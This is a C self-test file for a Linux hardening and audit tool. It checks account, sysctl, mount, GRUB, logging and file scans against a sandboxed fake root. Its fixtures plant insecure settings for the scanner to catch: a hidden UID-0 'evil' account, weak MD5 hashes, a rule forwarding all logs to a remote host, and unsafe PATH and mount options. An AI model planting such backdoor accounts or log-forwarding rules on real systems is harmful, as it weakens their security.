/* selftest_linux3.c — Linux v1 移植（bash 59 项补齐的 39 项 + 3 个 v2 差集）自检。
 * 模式与 tests/selftest_linux2.c 一致：mkdtemp 沙箱 + CCS_AUDIT_ROOT，经
 * registry 合并表按 id 找项。分三类：
 *  A 全周期（FS/RP-chmod/QUARANTINE 类 fix）：scan FAIL → fix+commit → 复扫；
 *  B dry 周期（PKG/systemctl/usermod/host 命令类 fix 不感知沙箱根，禁止真执行）：
 *    scan FAIL → dry-run fix 排队 >0 且 dry commit 成功 → 造合格夹具 → 复扫；
 *  C 扫描契约（fix 按设计返回 2 的仅扫描项）。
 * 宿主机状态会渗入的扫描（lsmod/dpkg/ss 等）用 detail 子串断言，不用总状态断言，
 * 相关处在注释中标明。全部文件操作只发生在沙箱内；例外：sshd fix 对
 * AuthorizedKeysCommand 目标 /tmp/akc.sh 的 rm -f（文件不存在，无副作用，
 * 与 bash 在线口径一致）。 */
#include "selftest_linux3.h"
#include "selftest.h" /* spath_register/spath_release/spath_free_all */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>
#include <limits.h>

#include "../src/util.h"
#include "../src/config.h"
#include "../src/core/registry.h"
#include "../src/core/txn.h"
#include "../src/engine/engine.h"
#include "../src/vendor/linux/checks.h"

static int g_pass = 0, g_fail = 0;
static char g_sandbox[PATH_MAX];
static char g_vroot[PATH_MAX];
static FILE *g_devnull = NULL;
static int g_bkseq = 0;
static int g_cfgseq = 0;

#define CHECK(cond) do { \
    if (cond) { g_pass++; printf("PASS %s:%d\n", __func__, __LINE__); } \
    else { g_fail++; printf("FAIL %s:%d  (%s)\n", __func__, __LINE__, #cond); } \
} while (0)

static char *spath(const char *rel) { char *p = str_fmt("%s/%s", g_sandbox, rel); spath_register(p); return p; }
static char *vpath(const char *abs) { return str_fmt("%s%s", g_vroot, abs); }

static void wfile(const char *path, const char *content)
{
    char *dir = xstrdup(path);
    char *slash = strrchr(dir, '/');
    if (slash) { *slash = '\0'; mkdir_p(dir, 0755); }
    free(dir);
    FILE *f = fopen(path, "wb"); /* 夹具字节须跨平台一致：MSVCRT 文本模式会把 \n 转成 \r\n，POSIX 下 "wb" 与 "w" 等价 */
    if (!f) { fprintf(stderr, "selftest_linux3: cannot write %s\n", path); exit(1); }
    fputs(content, f);
    fclose(f);
    chmod(path, 0644); /* deep17 umask 无关 */
}

static void vwfile(const char *abs, const char *content)
{
    char *p = vpath(abs);
    wfile(p, content);
    free(p);
}

static void vmkdir(const char *abs, unsigned mode)
{
    char *p = vpath(abs);
    mkdir_p(p, (mode_t)mode);
    chmod(p, (mode_t)mode);
    free(p);
}

static void vrm(const char *abs)
{
    char *p = vpath(abs);
    rm_rf(p);
    free(p);
}

static void vchmod(const char *abs, unsigned mode)
{
    char *p = vpath(abs);
    chmod(p, (mode_t)mode);
    free(p);
}

static void set_cfg(const char *text)
{
    char name[32];
    snprintf(name, sizeof(name), "cfg%d.conf", g_cfgseq++);
    char *p = spath(name);
    wfile(p, text);
    if (cfg_load(p) != 0) { fprintf(stderr, "selftest_linux3: cfg_load failed\n"); exit(1); }
    spath_release(p);
}

static const struct check_item *find_item(const char *id)
{
    int n = 0;
    const struct check_item *all = registry_platform_all("linux", &n);
    for (int i = 0; i < n; i++)
        if (strcmp(all[i].id, id) == 0) return &all[i];
    return NULL;
}

static int scan_status(const struct check_item *it)
{
    struct findings f = {0};
    it->scan(&f);
    int s = findings_status(&f);
    findings_free(&f);
    return s;
}

static int scan_has(const struct check_item *it, const char *needle)
{
    struct findings f = {0};
    it->scan(&f);
    int found = 0;
    for (int i = 0; i < f.n; i++)
        if (strstr(f.v[i].detail, needle)) found = 1;
    findings_free(&f);
    return found;
}

static int scan_has_status(const struct check_item *it, int status, const char *needle)
{
    struct findings f = {0};
    it->scan(&f);
    int found = 0;
    for (int i = 0; i < f.n; i++)
        if (f.v[i].status == status && strstr(f.v[i].detail, needle)) found = 1;
    findings_free(&f);
    return found;
}

static int scan_has_fail(const struct check_item *it)
{
    struct findings f = {0};
    it->scan(&f);
    int found = 0;
    for (int i = 0; i < f.n; i++)
        if (f.v[i].status == F_FAIL) found = 1;
    findings_free(&f);
    return found;
}

static struct txn *mk_txn3(const char *item, int dry, struct txn_round **round_out)
{
    char bkname[64];
    snprintf(bkname, sizeof(bkname), "bk%d", g_bkseq++);
    char *bd = spath(bkname);
    struct txn_round *r = txn_round_begin(bd, g_devnull);
    spath_release(bd);
    struct txn *t = txn_new(r, item, dry);
    if (round_out) *round_out = r;
    return t;
}

/* B 类：dry-run fix 必须排队成功且 dry commit 成功 */
static void dry_fix_ok(const struct check_item *it)
{
    struct txn_round *rd = NULL;
    struct txn *t = mk_txn3(it->id, 1, &rd);
    CHECK(t != NULL);
    if (!t) { txn_round_end(rd); return; }
    CHECK(it->fix(t) == 0);
    CHECK(txn_action_count(t) > 0);
    CHECK(txn_commit(t) == 0);
    txn_free(t);
    txn_round_end(rd);
}

/* A 类：真 commit（仅 FS/RP 安全 fix 调用） */
static void real_fix_ok(const struct check_item *it)
{
    struct txn_round *rd = NULL;
    struct txn *t = mk_txn3(it->id, 0, &rd);
    CHECK(t != NULL);
    if (!t) { txn_round_end(rd); return; }
    CHECK(it->fix(t) == 0);
    CHECK(txn_commit(t) == 0);
    txn_free(t);
    txn_round_end(rd);
}

/* ---- 全套共享账户夹具（各测试按需改写，改后由后续测试自行恢复） ---- */
static const char *PASSWD_V1 =
    "root:x:0:0:root:/root:/bin/bash\n"
    "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
    "sysadm:x:500:500:sys:/home/sysadm:/bin/bash\n"
    "alice:x:1000:1000:Alice:/home/alice:/bin/bash\n"
    "bob:x:1001:1001:Bob:/home/bob:/bin/bash\n"
    "mallory:x:1002:1002:M:/home/mallory:/bin/bash\n"
    "evil:x:0:0::/home/evil:/bin/bash\n"
    "nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin\n";
static const char *GROUP_V1 =
    "root:x:0:\n"
    "daemon:x:1:\n"
    "sudo:x:27:alice,mallory\n"
    "adm:x:4:\n"
    "shadow:x:42:\n"
    "docker:x:999:mallory\n"
    "alice:x:1000:\n"
    "bob:x:1001:\n"
    "mallory:x:1002:\n"
    "devs:x:2000:alice\n";
static const char *SHADOW_V1 =
    "root:$6$rounds=5000$salt$hashvalue:19000:0:99999:7:::\n"
    "daemon:*:19000:0:99999:7:::\n"
    "alice:$6$xyzabc:19000:0:99999:7:::\n"
    "bob:$1$md5salt$md5hashvalue:19000:0:99999:7:::\n";

static void write_accounts(void)
{
    vwfile("/etc/passwd", PASSWD_V1);
    vwfile("/etc/group", GROUP_V1);
    vwfile("/etc/shadow", SHADOW_V1);
}

static void setup_vroot(void)
{
    char *vr = spath("vroot");
    snprintf(g_vroot, sizeof(g_vroot), "%s", vr);
    spath_release(vr);
    mkdir_p(g_vroot, 0755);
    write_accounts();
    vwfile("/etc/login.defs", "UMASK 027\nPASS_MAX_DAYS 90\n");
    vmkdir("/home/alice", 0755);
    vmkdir("/home/bob", 0755);
    vmkdir("/home/mallory", 0755);
    setenv("CCS_AUDIT_ROOT", g_vroot, 1);
    /* 基线配置：把各测试依赖的键显式置为中性值（cfg 为进程级状态，
     * 主 selftest 的残留键不可依赖） */
    set_cfg("[core]\n"
            "destructive = false\n"
            "quarantine_enabled = true\n"
            "[linux.accounts]\n"
            "expected_admins =\n"
            "std_sys_users = root daemon bin sys sync games man lp mail news uucp proxy backup list irc gnats nobody systemd-network systemd-resolve systemd-timesync messagebus sshd _apt Debian-exim\n"
            "force_password_reset_users =\n"
            "warn_weak_hashes = true\n"
            "require_root_locked = true\n"
            "[linux.system]\n"
            "enable_dpkg_verify = false\n"
            "enable_fix_fstab = true\n"
            "enable_fix_grub = true\n"
            "[linux.updates]\n"
            "update_check = true\n"
            "update_mode = ask\n"
            "[linux.security]\n"
            "enable_audit_rules = true\n"
            "[linux.apps]\n"
            "apps_compare_homes = true\n"
            "default_browser_required =\n"
            "[linux.desktop]\n"
            "enable_fix_desktop_lock = true\n");
}

/* ================= 注册表计数与顺序 ================= */
static void test_registry(void)
{
    int n = 0;
    const struct check_item *all = registry_platform_all("linux", &n);
    CHECK(n == 121); /* 54+39+8（v2 补充 7+deep14 F cis_file_access）+7+7+6，见旧注释 */
    static const char *const v1_ids[] = {
        "admins", "group_members", "uid0", "hidden_users", "root_lock",
        "kernel_modules", "umask", "mounts", "grub", "media_files",
        "answer_files", "pkg_tamper", "system_hardening", "client_hygiene",
        "log_health", "web_root", "orphan_files", "listening_ports",
        "prohibited_software", "persistence_shell", "updates", "apt_sources",
        "firewall", "hosts", "resolv", "sshd", "security_tools",
        "auditd_rules", "fail2ban", "ssh_brute", "chrome_policies",
        "firefox_policies", "user_apps", "default_browser", "runtimes",
        "screen_lock", "autostart", "suspicious_files", "symlinks", NULL
    };
    for (int i = 0; v1_ids[i]; i++) CHECK(find_item(v1_ids[i]) != NULL);
    /* bash 注册表顺序：users(0) admins(1) … empty_passwd 落点(5) … symlinks(60) */
    CHECK(all[0].id && strcmp(all[0].id, "users") == 0);
    CHECK(strcmp(all[1].id, "admins") == 0);
    CHECK(strcmp(all[5].id, "empty_password_fields") == 0);
    CHECK(strcmp(all[60].id, "symlinks") == 0);
}

/* ================= accounts 组 ================= */
static void test_admins(void)
{
    const struct check_item *it = find_item("admins");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[linux.accounts]\nexpected_admins = alice\n");
    CHECK(scan_has_status(it, F_FAIL, "基线外管理员"));
    CHECK(scan_has_status(it, F_WARN, "高权组 docker"));
    set_cfg("[core]\ndestructive = true\n"
            "[linux.accounts]\nremove_unexpected_admins = true\n");
    dry_fix_ok(it); /* gpasswd/usermod 为宿主机命令，只 dry 验证排队 */
    /* 合格夹具：sudo 仅 alice、docker 清空 */
    vwfile("/etc/group",
           "root:x:0:\ndaemon:x:1:\nsudo:x:27:alice\nadm:x:4:\nshadow:x:42:\n"
           "docker:x:999:\nalice:x:1000:\nbob:x:1001:\nmallory:x:1002:\ndevs:x:2000:alice\n");
    CHECK(scan_status(it) == F_PASS);
    write_accounts();
    set_cfg("[core]\ndestructive = false\n[linux.accounts]\nremove_unexpected_admins = false\n");
}

static void test_group_members(void)
{
    const struct check_item *it = find_item("group_members");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[linux.accounts]\nrequired_group_members = alice:devs bob:devs carol:ops\n");
    { char *pw = str_fmt("%s%s", PASSWD_V1, "carol:x:1003:1003:C:/home/carol:/bin/bash\n");
      vwfile("/etc/passwd", pw); free(pw); }
    CHECK(scan_has_status(it, F_FAIL, "关键组成员缺失"));
    CHECK(scan_has_status(it, F_FAIL, "关键组 ops 不存在"));
    dry_fix_ok(it);
    vwfile("/etc/group",
           "root:x:0:\ndaemon:x:1:\nsudo:x:27:alice,mallory\nadm:x:4:\nshadow:x:42:\n"
           "docker:x:999:mallory\nalice:x:1000:\nbob:x:1001:\nmallory:x:1002:\n"
           "devs:x:2000:alice,bob\nops:x:2001:carol\n");
    CHECK(scan_status(it) == F_PASS);
    write_accounts();
}

static void test_uid0(void)
{
    const struct check_item *it = find_item("uid0");
    CHECK(it != NULL);
    if (!it) return;
    CHECK(scan_has_status(it, F_FAIL, "隐藏 root"));
    /* destructive 关：fix 跳过 */
    struct txn_round *rd = NULL;
    struct txn *t = mk_txn3(it->id, 1, &rd);
    CHECK(t != NULL);
    if (t) { CHECK(it->fix(t) == 2); txn_free(t); }
    txn_round_end(rd);
    set_cfg("[core]\ndestructive = true\n");
    dry_fix_ok(it); /* userdel 为宿主机命令，只 dry 验证 */
    set_cfg("[core]\ndestructive = false\n");
    /* 去掉 evil 后 PASS */
    vwfile("/etc/passwd",
           "root:x:0:0:root:/root:/bin/bash\n"
           "alice:x:1000:1000:Alice:/home/alice:/bin/bash\n");
    CHECK(scan_status(it) == F_PASS);
    write_accounts();
}

static void test_hidden_users(void)
{
    const struct check_item *it = find_item("hidden_users");
    CHECK(it != NULL);
    if (!it) return;
    CHECK(scan_status(it) == F_WARN);
    CHECK(scan_has_status(it, F_WARN, "可登录 shell"));
    CHECK(scan_has_status(it, F_WARN, "非标准系统账户"));
    set_cfg("[core]\ndestructive = true\n");
    dry_fix_ok(it); /* usermod 为宿主机命令，只 dry 验证 */
    set_cfg("[core]\ndestructive = false\n");
    /* 移除 sysadm 后 PASS */
    vwfile("/etc/passwd",
           "root:x:0:0:root:/root:/bin/bash\n"
           "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
           "alice:x:1000:1000:Alice:/home/alice:/bin/bash\n");
    CHECK(scan_status(it) == F_PASS);
    write_accounts();
}

static void test_root_lock(void)
{
    const struct check_item *it = find_item("root_lock");
    CHECK(it != NULL);
    if (!it) return;
    CHECK(scan_has_status(it, F_FAIL, "root 密码未锁定"));
    dry_fix_ok(it); /* passwd -l 为宿主机命令，只 dry 验证 */
    vwfile("/etc/shadow",
           "root:!$6$rounds=5000$salt$hashvalue:19000:0:99999:7:::\n"
           "daemon:*:19000:0:99999:7:::\n"
           "alice:$6$xyzabc:19000:0:99999:7:::\n"
           "bob:$1$md5salt$md5hashvalue:19000:0:99999:7:::\n");
    CHECK(scan_status(it) == F_PASS);
    write_accounts();
}

/* v2 差集：empty_passwd 的弱哈希监督落在 empty_password_fields */
static void test_empty_passwd_delta(void)
{
    const struct check_item *it = find_item("empty_password_fields");
    CHECK(it != NULL);
    if (!it) return;
    /* 共享 shadow 中 bob 为 $1$ MD5 哈希：无空口令（PASS 项）+ 弱哈希 WARN */
    CHECK(scan_has_status(it, F_WARN, "弱哈希"));
    CHECK(!scan_has_status(it, F_FAIL, "空口令"));
}

/* ================= system 组 ================= */
static void test_kernel_modules(void)
{
    const struct check_item *it = find_item("kernel_modules");
    CHECK(it != NULL);
    if (!it) return;
    vwfile("/etc/modules", "# 注释\ncramfs\nlp\n");
    vmkdir("/etc/modprobe.d", 0755);
    CHECK(scan_has_status(it, F_FAIL, "/etc/modules 持久加载危险模块"));
    CHECK(scan_has_status(it, F_WARN, "未加入 modprobe 黑名单"));
    /* fix 含 rmmod 宿主机步（ONFAIL_CONTINUE 亦不真跑），只 dry 验证排队；
     * lsmod 部分为宿主机状态，复扫用 detail 断言而非总状态 */
    struct txn_round *rd = NULL;
    struct txn *t = mk_txn3(it->id, 1, &rd);
    CHECK(t != NULL);
    if (t) {
        CHECK(it->fix(t) == 0);
        CHECK(txn_commit(t) == 0);
        txn_free(t);
    }
    txn_round_end(rd);
    /* 合格夹具：黑名单文件就位 + /etc/modules 已注释 */
    vwfile("/etc/modprobe.d/mint-audit-blacklist.conf",
           "blacklist cramfs\ninstall cramfs /bin/true\nblacklist freevxfs\n"
           "blacklist jffs2\nblacklist hfs\nblacklist hfsplus\nblacklist udf\n"
           "blacklist squashfs\nblacklist tipc\nblacklist rds\nblacklist sctp\n"
           "blacklist dccp\nblacklist usb-storage\n"
           "blacklist firewire-core\nblacklist atm\nblacklist can\n");
    vwfile("/etc/modules", "#cramfs\nlp\n");
    CHECK(!scan_has(it, "持久加载危险模块"));
    CHECK(!scan_has(it, "未加入 modprobe 黑名单"));
}

/* v2 补充：sysctl 基线条目语义（">=N" 不低于 / "?" 可选 / 精确相等） */
static void test_sysctl_entry_semantics(void)
{
    int opt = -1;
    CHECK(ccs_test_sysctl_entry_ok("kernel.yama.ptrace_scope=>=1", "1", &opt) == 1 && opt == 0);
    CHECK(ccs_test_sysctl_entry_ok("kernel.yama.ptrace_scope=>=1", "2", &opt) == 1);   /* 更严格也合规 */
    CHECK(ccs_test_sysctl_entry_ok("kernel.yama.ptrace_scope=>=1", "0", &opt) == 0);
    CHECK(ccs_test_sysctl_entry_ok("kernel.kptr_restrict=>=2", "1", &opt) == 0);
    CHECK(ccs_test_sysctl_entry_ok("kernel.kptr_restrict=>=2", "x", &opt) == 0);       /* 非数字不当作合规 */
    CHECK(ccs_test_sysctl_entry_ok("fs.protected_hardlinks=1", "1", &opt) == 1);
    CHECK(ccs_test_sysctl_entry_ok("fs.protected_hardlinks=1", "2", &opt) == 0);       /* 精确目标：2≠1 */
    CHECK(ccs_test_sysctl_entry_ok("?kernel.apparmor_restrict_unprivileged_unconfined=1", "1", &opt) == 1 && opt == 1);
}

/* 审查 P2：sysctl_current 须走 RP() 读假根 /proc/sys，而非宿主真实
 * /proc/sys——否则自检无法夹具化、结果随宿主而变。夹具只设两个键，
 * 避免整条基线逐个写夹具。 */
static void test_sysctl_fake_root(void)
{
    const struct check_item *it = find_item("sysctl");
    CHECK(it != NULL);
    if (!it) return;

    /* 正：夹具值合规 → 无 FAIL（P2-19 合并语义：配置只覆盖同键，
     * 其余基线键在假根缺 /proc 值只 WARN，故整体 WARN 非 PASS）。 */
    set_cfg("[linux.sysctl]\nparams = net.ipv4.ip_forward=0 kernel.randomize_va_space=>=2\n");
    vwfile("/proc/sys/net/ipv4/ip_forward", "0\n");
    vwfile("/proc/sys/kernel/randomize_va_space", "2\n");
    CHECK(scan_status(it) == F_WARN);
    /* deep17 P2-6：运行时合规但未持久化 = WARN，不再 PASS 汇总 */
    CHECK(scan_has_status(it, F_WARN, "未落盘持久化"));
    CHECK(!scan_has_status(it, F_FAIL, "net.ipv4.ip_forward"));

    /* 反：夹具值违规 → FAIL 逐项点名（宿主真实值不得干扰）。 */
    vwfile("/proc/sys/net/ipv4/ip_forward", "1\n");
    vwfile("/proc/sys/kernel/randomize_va_space", "0\n");
    CHECK(scan_status(it) == F_FAIL);
    CHECK(scan_has_status(it, F_FAIL, "net.ipv4.ip_forward = 1"));
    CHECK(scan_has_status(it, F_FAIL, "kernel.randomize_va_space = 0"));
    set_cfg("[linux.sysctl]\nparams =\n");
}

static void test_umask(void)
{
    const struct check_item *it = find_item("umask");
    CHECK(it != NULL);
    if (!it) return;
    vwfile("/etc/login.defs", "UMASK 022\nPASS_MAX_DAYS 90\n");
    vwfile("/etc/profile", "umask 022\nPATH=/tmp/x:$PATH\nexport PATH\n");
    vmkdir("/etc/profile.d", 0755);
    set_cfg("[linux.system]\ndefault_umask = 027\n[linux.shell]\ntmout_seconds = 900\n");
    CHECK(scan_has_status(it, F_FAIL, "UMASK=022"));
    CHECK(scan_has_status(it, F_FAIL, "PATH 含当前目录"));
    CHECK(scan_has_status(it, F_FAIL, "未设置 TMOUT"));
    real_fix_ok(it); /* 纯 FS 动作，可真 commit */
    CHECK(scan_has_status(it, F_PASS, "UMASK=027 符合基线"));
    CHECK(!scan_has(it, "过宽 umask"));
    CHECK(scan_has_status(it, F_PASS, "TMOUT=900"));
    /* PATH 行 bash fix 不处理（仅报告）：手工修后全 PASS */
    vwfile("/etc/profile", "#umask 022\nPATH=/usr/bin:$PATH\nexport PATH\n");
    CHECK(scan_status(it) == F_PASS);
    vwfile("/etc/login.defs", "UMASK 027\nPASS_MAX_DAYS 90\n");
}

static void test_mounts(void)
{
    const struct check_item *it = find_item("mounts");
    CHECK(it != NULL);
    if (!it) return;
    vmkdir("/tmp", 0777);
    vmkdir("/var/tmp", 01777);
    vmkdir("/dev/shm", 0755);
    vwfile("/etc/fstab",
           "UUID=x / ext4 defaults 0 1\n"
           "UUID=y /tmp ext4 defaults 0 2\n"
           "tmpfs /dev/shm tmpfs mode=0777 0 0\n"
           "/dev/nonexistent1 /data ext4 defaults 0 2\n"
           "UUID=z /home ext4 defaults,user 0 2\n"
           "UUID=w /home ext4 defaults 0 2\n");
    CHECK(scan_has_status(it, F_FAIL, "/tmp 缺少加固选项"));
    CHECK(scan_has_status(it, F_FAIL, "过宽 mode"));
    CHECK(scan_has_status(it, F_FAIL, "失效设备条目"));
    CHECK(scan_has_status(it, F_FAIL, "user/users"));
    real_fix_ok(it); /* FS_WRITE fstab + RP chmod，可真 commit */
    CHECK(!scan_has(it, "/tmp 缺少加固选项"));
    CHECK(!scan_has(it, "过宽 mode"));
    CHECK(!scan_has(it, "失效设备条目"));
    CHECK(!scan_has(it, "user/users"));
    /* fstab 内容直查：/tmp 已补 nodev、tmpfs mode 已加粘滞位 */
    char *p = vpath("/etc/fstab");
    char *content = NULL;
    CHECK(eng_read(p, &content, NULL) == 0 && content != NULL);
    if (content) {
        CHECK(strstr(content, "nodev") != NULL);
        CHECK(strstr(content, "mode=1777") != NULL);
        free(content);
    }
    free(p);
    /* deep17 P2-7：fix 去重重复挂载点，复扫不再报重复 */
    CHECK(!scan_has_status(it, F_FAIL, "挂载点重复"));
    vchmod("/tmp", 0755);
}

static void test_grub(void)
{
    const struct check_item *it = find_item("grub");
    CHECK(it != NULL);
    if (!it) return;
    vwfile("/etc/default/grub",
           "GRUB_CMDLINE_LINUX_DEFAULT=\"quiet apparmor=0 audit=1\"\n");
    CHECK(scan_has_status(it, F_FAIL, "含危险项"));
    CHECK(scan_has_status(it, F_FAIL, "缺少加固项"));
    /* deep23：grub 只查不改。即使 enable_fix_grub=true，
     * fix 也必须返回 2、零排队且不改文件。 */
    struct txn_round *rd = NULL;
    struct txn *t = mk_txn3(it->id, 1, &rd);
    CHECK(t != NULL);
    if (t) {
        CHECK(it->fix(t) == 2);
        CHECK(txn_action_count(t) == 0);
        CHECK(txn_commit(t) == 0);
        txn_free(t);
    }
    txn_round_end(rd);
    CHECK(scan_has_status(it, F_FAIL, "audit-only 只查不改"));
    vwfile("/etc/default/grub",
           "GRUB_CMDLINE_LINUX_DEFAULT=\"quiet audit=1 audit_backlog_limit=8192 slab_nomerge init_on_alloc=1 init_on_free=1 page_poison=1 vsyscall=none\"\n");
    CHECK(scan_has_status(it, F_PASS, "GRUB 启动参数合规"));
}

static void test_pkg_tamper(void)
{
    const struct check_item *it = find_item("pkg_tamper");
    CHECK(it != NULL);
    if (!it) return;
    /* 默认未开启：PASS + fix 返回 2（bash 无 fix） */
    CHECK(scan_status(it) == F_PASS);
    struct txn_round *rd = NULL;
    struct txn *t = mk_txn3(it->id, 1, &rd);
    CHECK(t != NULL);
    if (t) { CHECK(it->fix(t) == 2); txn_free(t); }
    txn_round_end(rd);
}

static void test_system_hardening(void)
{
    const struct check_item *it = find_item("system_hardening");
    CHECK(it != NULL);
    if (!it) return;
    vwfile("/etc/systemd/system.conf", "[Manager]\nDefaultEnvironment=FOO=bar\n");
    vwfile("/etc/security/limits.conf", "* soft core 0\n* hard core unlimited\n");
    vwfile("/etc/securetty", "tty1\npts/0\n");
    vwfile("/etc/systemd/coredump.conf", "[Coredump]\nStorage=external\n");
    vwfile("/etc/logrotate.d/bad", "/var/log/bad.log {\n create 0666 root root\n}\n");
    vwfile("/etc/dpkg/dpkg.cfg.d/excl", "path-exclude=/usr/bin/*\n");
    CHECK(scan_has_status(it, F_FAIL, "DefaultEnvironment"));
    CHECK(scan_has_status(it, F_FAIL, "path-exclude 覆盖"));
    CHECK(scan_has_status(it, F_FAIL, "无限 core"));
    real_fix_ok(it); /* destructive 关：仅 FS 动作真 commit */
    CHECK(!scan_has(it, "DefaultEnvironment"));
    CHECK(!scan_has(it, "path-exclude"));
    CHECK(!scan_has(it, "无限 core"));
    CHECK(!scan_has(it, "pts 条目"));
    CHECK(!scan_has(it, "coredump.conf 未禁用"));
    CHECK(!scan_has(it, "过宽 create"));
}

static void test_log_health(void)
{
    const struct check_item *it = find_item("log_health");
    CHECK(it != NULL);
    if (!it) return;
    vwfile("/etc/systemd/journald.conf", "[Journal]\nStorage=volatile\n");
    vwfile("/etc/rsyslog.conf", "# main\n");
    vwfile("/etc/rsyslog.d/50-fwd.conf", "*.* @@logs.example.com:514\n");
    vwfile("/etc/aliases", "root: admin@example.com\n");
    CHECK(scan_status(it) == F_FAIL);
    CHECK(scan_has_status(it, F_FAIL, "Storage=volatile"));
    CHECK(scan_has_status(it, F_FAIL, "远程转发规则"));
    real_fix_ok(it);
    CHECK(scan_status(it) == F_PASS);
}

/* ================= files 组 ================= */
/* 把 passwd/group 文本中第 3 字段（uid/gid 列）等于 id 的行摘除，
 * 返回新串（调用方 free）。test_orphan_files 的非 root 回退路径用。 */
static char *acct_without_id(const char *content, long id)
{
    struct sbuf sb;
    sb_init(&sb);
    const char *p = content;
    while (p && *p) {
        const char *eol = strchr(p, '\n');
        size_t len = eol ? (size_t)(eol - p) : strlen(p);
        const char *c1 = memchr(p, ':', len);
        const char *c2 = c1 ? memchr(c1 + 1, ':', len - (size_t)(c1 + 1 - p)) : NULL;
        const char *c3 = c2 ? memchr(c2 + 1, ':', len - (size_t)(c2 + 1 - p)) : NULL;
        int drop = 0;
        if (c2 && c3) {
            char tmp[24];
            size_t fl = (size_t)(c3 - (c2 + 1));
            if (fl > 0 && fl < sizeof(tmp)) {
                memcpy(tmp, c2 + 1, fl);
                tmp[fl] = '\0';
                drop = (atol(tmp) == id);
            }
        }
        if (!drop) {
            sb_addn(&sb, p, len);
            if (eol) sb_addn(&sb, "\n", 1);
        }
        if (!eol) break;
        p = eol + 1;
    }
    if (!sb.buf) return xstrdup("");
    return sb.buf;
}

/* passwd/group 文本中是否存在第 3 字段等于 id 的行 */
static int acct_has_id(const char *content, long id)
{
    const char *p = content;
    while (p && *p) {
        const char *eol = strchr(p, '\n');
        size_t len = eol ? (size_t)(eol - p) : strlen(p);
        const char *c1 = memchr(p, ':', len);
        const char *c2 = c1 ? memchr(c1 + 1, ':', len - (size_t)(c1 + 1 - p)) : NULL;
        const char *c3 = c2 ? memchr(c2 + 1, ':', len - (size_t)(c2 + 1 - p)) : NULL;
        if (c2 && c3) {
            char tmp[24];
            size_t fl = (size_t)(c3 - (c2 + 1));
            if (fl > 0 && fl < sizeof(tmp)) {
                memcpy(tmp, c2 + 1, fl);
                tmp[fl] = '\0';
                if (atol(tmp) == id) return 1;
            }
        }
        if (!eol) break;
        p = eol + 1;
    }
    return 0;
}

static void test_orphan_files(void)
{
    const struct check_item *it = find_item("orphan_files");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[linux.files]\norphan_scan_dirs = /home\n"
            "[core]\ndestructive = true\nquarantine_enabled = true\n");
    vwfile("/home/alice/orphan.bin", "x");
    char *p = vpath("/home/alice/orphan.bin");
    int fixture_rewritten = 0;
    int orphan_ready = 0;
    if (chown(p, 9999, 9999) == 0) {
        orphan_ready = 1; /* 属主已改为夹具中不存在的 9999 */
    } else {
        /* 非 root 无 CAP_CHOWN，文件仍属运行用户；若其 uid/gid 恰在夹具
         * passwd/group 内（如 CI runner 的 1001 与夹具 bob 撞号），扫描
         * 不会判无主。改为把当前 uid/gid 从夹具 passwd/group 摘除，使
         * 文件经同一判定路径成为无主文件；测后 write_accounts() 恢复。 */
        char *pw = NULL, *gr = NULL;
        char *pwp = vpath("/etc/passwd");
        char *grp = vpath("/etc/group");
        if (eng_read(pwp, &pw, NULL) == 0 && pw) {
            char *np = acct_without_id(pw, (long)getuid());
            vwfile("/etc/passwd", np);
            free(np);
        }
        if (eng_read(grp, &gr, NULL) == 0 && gr) {
            char *ng = acct_without_id(gr, (long)getgid());
            vwfile("/etc/group", ng);
            free(ng);
        }
        free(pw); free(gr);
        /* 验证摘除生效：夹具 passwd/group 已不含当前 uid/gid */
        char *npw = NULL, *ngr = NULL;
        orphan_ready =
            eng_read(pwp, &npw, NULL) == 0 && npw && !acct_has_id(npw, (long)getuid()) &&
            eng_read(grp, &ngr, NULL) == 0 && ngr && !acct_has_id(ngr, (long)getgid());
        free(npw); free(ngr);
        free(pwp); free(grp);
        fixture_rewritten = 1;
    }
    free(p);
    CHECK(orphan_ready); /* 夹具文件已处于无主状态（chown 改属主或摘除条目） */
    CHECK(scan_has_status(it, F_FAIL, "无主文件"));
    real_fix_ok(it); /* QUARANTINE 在沙箱内真移走 */
    CHECK(scan_status(it) == F_PASS);
    if (fixture_rewritten) write_accounts();
    set_cfg("[core]\ndestructive = false\n");
}

static void test_media_files(void)
{
    const struct check_item *it = find_item("media_files");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[linux.files]\nmedia_scan_dirs = /home /tmp /opt\n"
            "[core]\ndestructive = true\nquarantine_enabled = true\n");
    vwfile("/home/alice/song.mp3", "x");
    vwfile("/home/alice/photo.JPG", "x");
    vwfile("/home/alice/.cache/skip.mp3", "x");
    vwfile("/opt/CyberPatriot/keep.mp3", "x");
    CHECK(scan_has_status(it, F_FAIL, "song.mp3"));
    CHECK(!scan_has(it, "skip.mp3"));
    CHECK(!scan_has(it, "keep.mp3"));
    real_fix_ok(it);
    CHECK(scan_status(it) == F_PASS);
    set_cfg("[core]\ndestructive = false\n");
}

static void test_answer_files(void)
{
    const struct check_item *it = find_item("answer_files");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[linux.files]\nanswer_files = /home/alice/answers.txt|flag{test}\n");
    vwfile("/home/alice/answers.txt", "Question 1\n<Type Answer Here>\n");
    CHECK(scan_has_status(it, F_FAIL, "未作答"));
    real_fix_ok(it);
    CHECK(scan_status(it) == F_PASS);
}

static void test_suspicious_files(void)
{
    const struct check_item *it = find_item("suspicious_files");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[linux.files]\nsuspicious_scan_dirs = /tmp /home\n"
            "[core]\ndestructive = true\nquarantine_enabled = true\n");
    vwfile("/tmp/run.sh", "#!/bin/sh\ntrue\n");
    vwfile("/home/alice/passwords.txt", "x");
    vwfile("/home/alice/ccs-kit/tool/bootstrap.sh", "#!/bin/sh\ntrue\n");
    CHECK(scan_has_status(it, F_FAIL, "run.sh"));
    CHECK(scan_has_status(it, F_FAIL, "passwords.txt"));
    CHECK(!scan_has(it, "bootstrap.sh")); /* 工具自身目录排除 */
    real_fix_ok(it);
    CHECK(scan_status(it) == F_PASS);
    set_cfg("[core]\ndestructive = false\n");
}

static void test_symlinks(void)
{
